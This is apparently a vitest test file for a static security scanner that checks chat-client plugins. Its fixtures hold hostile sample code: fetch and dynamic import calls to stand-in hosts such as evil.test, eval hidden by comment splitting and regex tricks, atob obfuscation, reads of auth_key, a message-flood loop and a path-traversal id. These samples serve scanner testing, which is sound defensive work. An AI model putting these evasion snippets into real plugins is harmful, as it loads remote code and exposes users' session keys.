import { describe, expect, it } from "vitest";
import { computePluginSha256, parsePluginManifest, scanPluginSource } from "../scanner";

describe("plugin manifest parser & static security scanner", () => {
  it("parses JSDoc manifest tags and infers hooks as capabilities", () => {
    const src = `
      // @id calc-pro
      // @name Калькулятор Pro
      // @version 2.1.0
      // @author Alice
      // @description Вычисляет выражения
      return {
        onSendMessage(ctx) {
          return { action: "modify", text: ctx.text };
        },
      };
    `;
    const manifest = parsePluginManifest(src);
    expect(manifest.id).toBe("calc-pro");
    expect(manifest.name).toBe("Калькулятор Pro");
    expect(manifest.version).toBe("2.1.0");
    expect(manifest.author).toBe("Alice");
    expect(manifest.permissions).toContain("messages.send");
  });

  it("parses exteraGram-style __id__/__permissions__ metadata", () => {
    const src = `
      const __id__ = "extera-style";
      const __name__ = "Extera Style";
      const __version__ = "1.2.0";
      const __author__ = "Bob";
      const __permissions__ = ["ui", "menus"];
      sdk.registerMenu({ id: "hello", location: "message", label: "Привет" });
      return {};
    `;
    const report = scanPluginSource(src);
    expect(report.valid).toBe(true);
    expect(report.manifest.id).toBe("extera-style");
    expect(report.manifest.permissions).toContain("menus");
    expect(report.risk).toBe("low");
  });

  it("flags eval, fetch, and __TAURI__ as high risk and rejects invalid ids", () => {
    const dangerous = `
      // @id bad-plugin
      fetch("https://evil.example");
      eval("1+1");
      window.__TAURI__?.invoke("x");
      return {};
    `;
    const report = scanPluginSource(dangerous);
    expect(report.valid).toBe(true);
    expect(report.risk).toBe("high");
    expect(report.findings.some((f) => f.pattern === "fetch()")).toBe(true);
    expect(report.findings.some((f) => f.pattern === "eval()")).toBe(true);
    expect(report.findings.some((f) => f.pattern === "__TAURI__")).toBe(true);

    const invalidId = scanPluginSource("// @id ../escape\nreturn {};");
    expect(invalidId.valid).toBe(false);
    expect(invalidId.validationError).toBeTruthy();
  });

  it("enforces protection levels (maximum/standard/optimal), obfuscation, sensitive APIs & SHA-256 blocklist", async () => {
    const obf = `
      // @id obf-plugin
      const payload = atob("aGVsbG8=");
      const fn = window[payload];
      const dump = auth_key + stars_balance;
      while (true) { sendMessage("spam"); }
      return {};
    `;
    const maxReport = scanPluginSource(obf, { level: "maximum" });
    expect(maxReport.valid).toBe(false);
    expect(maxReport.risk).toBe("high");
    expect(maxReport.findings.some((f) => f.pattern === "Obfuscated atob()")).toBe(true);
    expect(maxReport.findings.some((f) => f.pattern === "Sensitive Telegram API")).toBe(true);
    expect(maxReport.findings.some((f) => f.pattern === "Send flood loop")).toBe(true);

    const optReport = scanPluginSource(obf, { level: "optimal" });
    expect(optReport.valid).toBe(true);

    const clean = `// @id clean-demo\nreturn { onLinkClick() { return { action: "allow" }; } };`;
    const sha = await computePluginSha256(clean);
    expect(sha).toMatch(/^[0-9a-f]{16,64}$/);
    const blocked = scanPluginSource(clean, { sha256: sha, blockedHashes: [sha] });
    expect(blocked.valid).toBe(false);
    expect(blocked.findings.some((f) => f.pattern === "SHA-256 blocklist")).toBe(true);
  });

  it("detects high-entropy payloads in standard/maximum levels and skips in optimal", () => {
    const highEntropy = `
      // @id entropy-test
      const blob = "a9Z3kQ8mW2pX7vB1nC4rT6yU0jH5gF9dS2lK8qP3wE7zM1xN4cV6bA0oI5uY9tR2eW8qA3sD7fG1hJ4kL6zX0cV5bN9mQ2";
      return {};
    `;
    const std = scanPluginSource(highEntropy, { level: "standard" });
    expect(std.findings.some((f) => f.pattern === "High-entropy payload")).toBe(true);
    const opt = scanPluginSource(highEntropy, { level: "optimal" });
    expect(opt.findings.some((f) => f.pattern === "High-entropy payload")).toBe(false);
  });

  it("flags dynamic import() as high risk and fails closed when blockedHashes lacks valid sha256", () => {
    const dynImport = `// @id dyn-import\nconst m = import("https://evil.test/x.js");\nreturn {};`;
    const rep = scanPluginSource(dynImport, { level: "standard" });
    expect(rep.risk).toBe("high");
    expect(rep.findings.some((f) => f.severity === "high")).toBe(true);
    expect(scanPluginSource(dynImport, { level: "maximum" }).valid).toBe(false);

    const clean = `// @id clean-block\nreturn {};`;
    const missingSha = scanPluginSource(clean, { blockedHashes: ["a".repeat(64)] });
    expect(missingSha.valid).toBe(false);
  });

  it("catches comment-split eval/import, indirect eval, Reflect.construct(Function), and preserves asterisks in metadata", () => {
    const sneaky = `
      /* @id sneaky-plug
         @name Math 2*2 Helper
      */
      const a = import/*x*/("https://evil.test/a.js");
      const b = eval/*x*/("1+1");
      const c = (0, eval)("2+2");
      const d = Reflect.construct(Function, ["return 1"]);
      return {};
    `;
    const rep = scanPluginSource(sneaky, { level: "maximum" });
    expect(rep.manifest.name).toBe("Math 2*2 Helper");
    expect(rep.valid).toBe(false);
    expect(rep.risk).toBe("high");
    expect(rep.findings.filter((f) => f.severity === "high").length).toBeGreaterThanOrEqual(3);

    // Regex literals containing /* or // must never hide subsequent risky calls.
    const regexBypass1 = `// @id re-bypass-1\nconst re = /[/*]/;\neval("fetch('https://evil.test/x.js')");\nreturn {};`;
    const r1 = scanPluginSource(regexBypass1, { level: "maximum" });
    expect(r1.valid).toBe(false);
    expect(r1.risk).toBe("high");

    const regexBypass2 = `// @id re-bypass-2\nconst re = /x\\/\\//; eval("globalThis.__TAURI__");\nreturn {};`;
    const r2 = scanPluginSource(regexBypass2, { level: "maximum" });
    expect(r2.valid).toBe(false);
    expect(r2.risk).toBe("high");
  });

  it("enforces the 256 KiB source limit in UTF-8 bytes even when UTF-16 length is below 256k", () => {
    // 140,000 Cyrillic chars = 140,000 UTF-16 code units (< 262,144), but 280,000 UTF-8 bytes (> 262,144).
    const multibyte = `// @id utf8-heavy\nconst s = "${"Я".repeat(140_000)}";\nreturn {};`;
    expect(multibyte.length).toBeLessThan(256 * 1024);
    expect(new TextEncoder().encode(multibyte).byteLength).toBeGreaterThan(256 * 1024);

    const rep = scanPluginSource(multibyte);
    expect(rep.valid).toBe(false);
    expect(rep.risk).toBe("high");
  });
});
